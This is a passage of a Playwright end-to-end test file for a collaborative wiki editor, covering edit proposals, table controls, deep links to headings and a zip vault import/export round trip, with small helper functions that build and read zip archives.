    ["Prepare.", "Backspace", "Pack.", ["Pack.", "Note.", "Wash. Use cold water.", "Pack.", "The end."]],
    ["Pack.", "Backspace", "Prepare.", ["Pack.", "Note.", "Wash. Use cold water.", "Prepare.", "The end."]],
  ] as const) {
    const paragraph = theirs.locator(":scope > p").filter({ hasText: new RegExp(`^${block}$`) });
    await paragraph.last().click();
    await second.keyboard.press("End");
    // All of its text, and not the start of the next one, as three clicks may take.
    if (key === "Backspace") await second.keyboard.press("Shift+Home");
    await second.keyboard.press(key);
    await second.keyboard.type(typed);
    for (const [n, text] of all.entries())
      await expect(editor.locator(":scope > p").nth(n)).toContainText(text);
    await expect(change).toHaveCount(0);
    await expect(marks).toHaveCount(0);
    await expect(panel.getByText("Scrub.")).toBeVisible();
    await expect(panel.getByRole("button", { name: t("wiki", "proposals.accept") })).toBeEnabled();
    await expect(panel.getByRole("button", { name: t("wiki", "proposals.reject") })).toBeEnabled();
  }
  await panel.getByRole("button", { name: t("wiki", "proposals.reject") }).click();
  await expect(panel).toHaveCount(0);
  await expect(editor).toContainText("Wash. Use cold water.");
  await other.close();
});

test("a proposal on a line of a quoted code block strikes that alone, also once the page is edited", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Fruit";
  const api = await apiAs(owner);
  const body = "> ```banana\n> ana\n> tail\n> ```\n\nThe end.";
  const slug = await createPage(api, owner, { title, body });
  await propose(api, owner, slug, { oldStr: "\n> ana", newStr: "\n> axa" });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit`);
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  await expect(editor).toHaveAttribute("contenteditable", "true");
  await expect(editor.locator(".wiki-proposed__old")).toHaveText(["n"]);
  await editor.getByText("The end.").click();
  await page.keyboard.press("End");
  await page.keyboard.type(" Really.");
  await expect(editor).toContainText("The end. Really.");
  await expect(editor.locator(".wiki-proposed__old")).toHaveText(["n"]);
});

const section = ["Pack.", "Inventory.", "Milk.", "Wash."];
// After each step of the other person: the page's blocks, with what is struck in <> and the card as |,
// followed by the published text it shows.
for (const { what, blocks, oldStr, newStr, opens, steps } of [
  {
    what: "copies it with the next one, and edits that",
    blocks: ["Prepare.", "Wash.", "Pack.", "The end."],
    oldStr: "Wash.",
    newStr: "Scrub.",
    opens: "Prepare. <Wash>. | Pack. The end.",
    steps: [
      ["Wash.", "Home", ["Wash.", "Pack."], "Prepare. Wash. |Wash. Pack. Wash. Pack. The end."],
      ["Pack.", "End", " Updated.", "Prepare. Wash. |Wash. Pack. Wash. Pack. Updated. The end."],
    ],
  },
  {
    what: "moves a longer section to before it",
    blocks: ["Prepare.", "Wash.", ...section, "Stop.", "The end."],
    oldStr: "Prepare.\n\nWash.",
    newStr: "Prepare.",
    opens: "Prepare. <Wash.> | Pack. Inventory. Milk. Wash. Stop. The end.",
    steps: [
      ["Wash.", "Backspace", section, "Prepare. Wash. |Prepare. Wash. Stop. The end."],
      ["Prepare.", "Home", section, `${section.join(" ")} Prepare. Wash. |Prepare. Wash. Stop. The end.`],
    ],
  },
] as const)
  test(`a proposal keeps its card, and no equal of its passage is struck, when someone ${what}`, async ({
    page,
    browser,
    server,
    t,
    seedUser,
    signIn,
    apiAs,
  }, testInfo) => {
    const owner = await seedUser({ workspace: "Harbour Café" });
    const teammate = await seedUser({ joins: { by: owner } });
    const title = "Closing checklist";
    const api = await apiAs(owner);
    const slug = await createPage(api, owner, { title, body: blocks.join("\n\n") });
    await propose(api, owner, slug, { oldStr, newStr });
    await signIn(owner);
    await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit`);
    const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
    const shows = () =>
      editor.evaluate((root) => {
        const all = [...(root.cloneNode(true) as Element).children].map((each) => {
          each.querySelector(".wiki-cursor")?.remove();
          const published = each.querySelector("del")?.textContent ?? "";
          if (each.querySelector("section.wiki-proposed")) return `|${published.replace(/\s+/g, " ")}`;
          const old = each.querySelector(".wiki-proposed__old")?.textContent;
          return old ? each.textContent?.replace(old, `<${old}>`) : each.textContent;
        });
        return all.join(" ");
      });
    await expect.poll(shows).toBe(opens);

    const other = await browserOf(browser, server, await apiAs(teammate), testInfo.project.use.locale);
    const second = await other.newPage();
    await second.goto(page.url());
    const theirs = second.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
    await expect(theirs).toHaveAttribute("contenteditable", "true");
    const named = (block: string) =>
      theirs
        .locator(":scope > p")
        .filter({ hasText: new RegExp(`^${block}$`) })
        .last();
    for (const [block, key, does, seen] of steps) {
      if (key === "Backspace")
        for (const each of does) {
          // All of its text, and then the empty block.
          await named(each).click();
          await second.keyboard.press("End");
          await second.keyboard.press("Shift+Home");
          await second.keyboard.press(key);
          await second.keyboard.press(key);
        }
      else {
        await named(block).click();
        await second.keyboard.press(key);
        for (const [n, line] of [does].flat().entries()) {
          if (n > 0) await second.keyboard.press("Enter");
          await second.keyboard.type(line);
        }
        if (key === "Home") await second.keyboard.press("Enter");
      }
      await expect.poll(shows).toBe(seen);
    }
    await other.close();
  });

test("a table's controls and its / menu add rows and align a column, and the page keeps them", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Prices";
  const api = await apiAs(owner);
  const body = "| Item | Price |\n| ---- | ----- |\n| Rye | 12 |\n\nAll in reais.";
  const slug = await createPage(api, owner, { title, body });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit`);
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  await expect(editor).toHaveAttribute("contenteditable", "true");
  const price = editor.getByRole("cell", { name: "12" });

  await price.hover();
  await editor.locator('[data-role="col-drag-handle"]').click();
  await editor.getByRole("button", { name: t("wiki", "table.align_col_right") }).click();
  await expect(price).toHaveCSS("text-align", "right");
  // The line under the last row, where a new one goes.
  const box = await price.boundingBox();
  if (box === null) throw new Error("the cell is not on screen");
  // The controls hide a moment after the pointer left for the buttons above, also once it is back.
  await expect(async () => {
    await price.hover();
    await page.mouse.move(box.x + box.width / 2, box.y + box.height - 3);
    await editor.getByRole("button", { name: t("wiki", "table.add_row") }).click({ timeout: 500 });
  }).toPass();
  await expect(editor.getByRole("row")).toHaveCount(3);
  await editor.getByRole("cell").last().click();
  await page.keyboard.type("15");
  // The same by the keyboard alone, from the menu of the cell: the arrows move in it, not in the table.
  await page.keyboard.type(" /");
  const menu = page.getByRole("listbox", { name: t("wiki", "slash.table.label") });
  const item = (id: "rowBelow" | "colRight") => menu.getByRole("option", { name: t("wiki", `slash.${id}`) });
  await page.keyboard.press("ArrowDown");
  await expect(item("colRight")).toHaveAttribute("aria-selected", "true");
  await page.keyboard.press("ArrowUp");
  await expect(item("rowBelow")).toHaveAttribute("aria-selected", "true");
  await page.keyboard.press("Enter");
  await expect(editor.getByRole("row")).toHaveCount(4);
  await page.keyboard.type("each");

  await page.getByRole("button", { name: t("wiki", "draft.publish") }).click();
  await expect(
    page.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 2 }) }),
  ).toBeVisible();
  const saved = (await (
    await api.get(`/api/v1/workspaces/${owner.workspace.id}/wiki/pages/${slug}`)
  ).json()) as { body: string };
  expect(saved.body).toMatch(
    /^\| Item \| +Price \|\n\| -+ \| -+: \|\n\| Rye +\| +12 \|\n\| +\| +15 each \|\n\| +\| +\|\n/,
  );
});

test("a wide table beside a proposal scrolls in the text column: no cell lies under the proposal", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Orders";
  const api = await apiAs(owner);
  const row = (word: string) => `| ${Array.from({ length: 9 }, (_, i) => `${word}${i}`).join(" | ")} |`;
  const rows = Array.from({ length: 12 }, () => row("Warehouse"));
  const body = [row("Department"), `|${" --- |".repeat(9)}`, ...rows, "", "Count the boxes."].join("\n");
  const slug = await createPage(api, owner, { title, body });
  await propose(api, owner, slug, { oldStr: "Count the boxes.", newStr: "Count the boxes twice." });

  // Narrow enough to squeeze the text, wide enough to keep the proposal beside it.
  await page.setViewportSize({ width: 820, height: 900 });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit&about=notes`);
  const proposals = page.getByRole("region", { name: t("wiki", "proposals.title", { count: 1 }) });
  const accept = proposals.getByRole("button", { name: t("wiki", "proposals.accept") });
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  const table = editor.getByRole("table");
  await expect(editor).toHaveAttribute("contenteditable", "true");
  await expect(accept).toBeVisible();
  const [text, notes] = [await table.boundingBox(), await proposals.boundingBox()];
  if (text === null || notes === null) throw new Error("the table or the proposal is not on screen");
  expect(notes.y).toBeLessThan(text.y + text.height);
  expect(text.x + text.width).toBeLessThanOrEqual(notes.x);

  // The last column is reached by scrolling the table, and still takes typing.
  const last = table.getByRole("cell", { name: "Warehouse8" }).first();
  await last.click();
  await page.keyboard.press("End");
  await page.keyboard.type(" north");
  await expect(table.getByRole("cell", { name: "Warehouse8 north" })).toBeInViewport();
  await expect(accept).toBeVisible();
});

test("accept a proposal that no longer applies: the person is told, and nothing is saved", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Closing checklist";
  const api = await apiAs(owner);
  const slug = await createPage(api, owner, { title, body: "Cover the oven." });
  await propose(api, owner, slug, { oldStr: "Cover the oven.", newStr: "Cover the oven well." });
  // Someone publishes a new text of that sentence before the review.
  const base = `/api/v1/workspaces/${owner.workspace.id}`;
  const edited = await api.put(`${base}/wiki/pages/${slug}`, {
    data: { body: "Cover the stove.", parentVersion: 1 },
  });
  if (!edited.ok()) throw new Error(`edit: HTTP ${edited.status()} ${await edited.text()}`);

  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?about=notes`);
  const proposals = page.getByRole("region", { name: t("wiki", "proposals.title", { count: 1 }) });
  await proposals.getByRole("button", { name: t("wiki", "proposals.accept") }).click();
  await expect(page.getByText(t("wiki", "proposals.staleCount", { count: 1 })).first()).toBeVisible();
  await expect(page.getByText(t("wiki", "proposals.state.stale"), { exact: true })).toBeVisible();
  // Counted at once: both notices would come together, and a waiting check passes once one fades.
  expect(await page.getByText(/^(Saved as version|Salva como versão)/).count()).toBe(0);
  const now = (await (await api.get(`${base}/wiki/pages/${slug}`)).json()) as {
    version: number;
    body: string;
  };
  expect(now).toMatchObject({ version: 2, body: "Cover the stove." });
});

test("a shared address with ?at= opens the page at that heading", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const filler = Array.from({ length: 40 }, (_, n) => `Filler paragraph ${n}.`).join("\n\n");
  const body = [
    "Intro.",
    filler,
    "## Deliveries",
    "Milk at ten.",
    filler,
    "## Closing",
    "Lock the door.",
    filler,
  ].join("\n\n");
  const title = "Long handbook";
  const slug = await createPage(await apiAs(owner), owner, { title, body });
  await signIn(owner);
  // The live document arrives late, as on a slow connection: the published text is on screen and
  // scrolled first, then the live editor takes its place and must land on the heading too.
  await page.routeWebSocket(/\/wiki\/collab/, (socket) => {
    const server = socket.connectToServer();
    server.onMessage((message) => setTimeout(() => socket.send(message), 1200));
  });
  // Opened straight from the address, as a new tab or a shared link would.
  await page.goto(
    `/workspace/${owner.workspace.id}/wiki/${slug}?at=${encodeURIComponent("Closing")}&mode=edit`,
  );
  await expect(
    page.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 1 }) }),
  ).toBeVisible();
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  await expect(editor).toHaveAttribute("contenteditable", "true");
  const heading = editor.getByRole("heading", { name: "Closing" });
  await expect(heading).toBeInViewport();
  // Still there once everything settled: nothing put the page back at the top.
  await page.waitForTimeout(1500);
  await expect(heading).toBeInViewport();
});

function crc32(data: Buffer): number {
  let c = 0xffffffff;
  for (const byte of data) {
    c ^= byte;
    for (let bit = 0; bit < 8; bit += 1) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
  }
  return (c ^ 0xffffffff) >>> 0;
}

function makeStoreZip(entries: { name: string; content: string }[]): Buffer {
  const locals: Buffer[] = [];
  const centrals: Buffer[] = [];
  let offset = 0;
  for (const entry of entries) {
    const name = Buffer.from(entry.name, "utf8");
    const data = Buffer.from(entry.content, "utf8");
    const crc = crc32(data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(data.length, 18);
    local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(name.length, 26);
    locals.push(local, name, data);
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(20, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt32LE(crc, 16);
    central.writeUInt32LE(data.length, 20);
    central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(name.length, 28);
    central.writeUInt32LE(offset, 42);
    centrals.push(central, name);
    offset += local.length + name.length + data.length;
  }
  const centralBuf = Buffer.concat(centrals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(centralBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, centralBuf, eocd]);
}

function readZipEntries(zip: Buffer): Map<string, string> {
  const out = new Map<string, string>();
  let eocd = -1;
  for (let i = zip.length - 22; i >= Math.max(0, zip.length - 65_557); i -= 1) {
    if (zip.readUInt32LE(i) === 0x06054b50) {
      eocd = i;
      break;
    }
  }
  if (eocd < 0) throw new Error("missing zip end of central directory");
  const count = zip.readUInt16LE(eocd + 10);
  let cursor = zip.readUInt32LE(eocd + 16);
  for (let i = 0; i < count; i += 1) {
    if (zip.readUInt32LE(cursor) !== 0x02014b50) throw new Error("invalid central directory entry");
    const method = zip.readUInt16LE(cursor + 10);
    const compressedSize = zip.readUInt32LE(cursor + 20);
    const nameLen = zip.readUInt16LE(cursor + 28);
    const extraLen = zip.readUInt16LE(cursor + 30);
    const commentLen = zip.readUInt16LE(cursor + 32);
    const localOffset = zip.readUInt32LE(cursor + 42);
    const name = zip.subarray(cursor + 46, cursor + 46 + nameLen).toString("utf8");
    const localNameLen = zip.readUInt16LE(localOffset + 26);
    const localExtraLen = zip.readUInt16LE(localOffset + 28);
    const start = localOffset + 30 + localNameLen + localExtraLen;
    const raw = zip.subarray(start, start + compressedSize);
    const content = method === 0 ? raw : inflateRawSync(raw);
    out.set(name, content.toString("utf8"));
    cursor += 46 + nameLen + extraLen + commentLen;
  }
  return out;
}

test("a wiki vault imports from a zip and exports back with its pages intact", async ({
  page,
  t,
  seedUser,
  signIn,
}) => {
  const owner = await seedUser({ workspace: "Vault Roundtrip" });
  const zip = makeStoreZip([
    { name: "Overview.md", content: "# Overview\nMain vault index note." },
    { name: "Guides/Setup.md", content: "# Setup\nKeep the boiler pressure steady." },
  ]);

  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki`);
  await page.getByTestId("wiki-import").setInputFiles({
    name: "vault.zip",
    mimeType: "application/zip",
    buffer: zip,
  });
  await expect(
    page.getByText(t("wiki", "import.vaultDone", { created: 2, skipped: 0, attachments: 0 })),
  ).toBeVisible();

  const tree = page.getByRole("navigation", { name: t("wiki", "index.tree") });
  await tree.getByRole("link", { name: "Setup", exact: true }).click();
  await expect(page.getByText("Keep the boiler pressure steady.")).toBeVisible();

  await page.goto(`/workspace/${owner.workspace.id}/wiki`);
  await page.getByRole("button", { name: t("wiki", "index.more") }).click();
  const [download] = await Promise.all([
    page.waitForEvent("download"),
    page.getByRole("menuitem", { name: t("wiki", "export.action") }).click(),
  ]);
  const stream = await download.createReadStream();
  const chunks: Buffer[] = [];
  for await (const chunk of stream) chunks.push(chunk as Buffer);
  const exported = [...readZipEntries(Buffer.concat(chunks)).entries()];
  expect(exported.find(([path]) => path.endsWith("Overview.md"))?.[1]).toContain("Main vault index note.");
  expect(exported.find(([path]) => path.endsWith("Setup.md"))?.[1]).toContain(
    "Keep the boiler pressure steady.",
  );
});
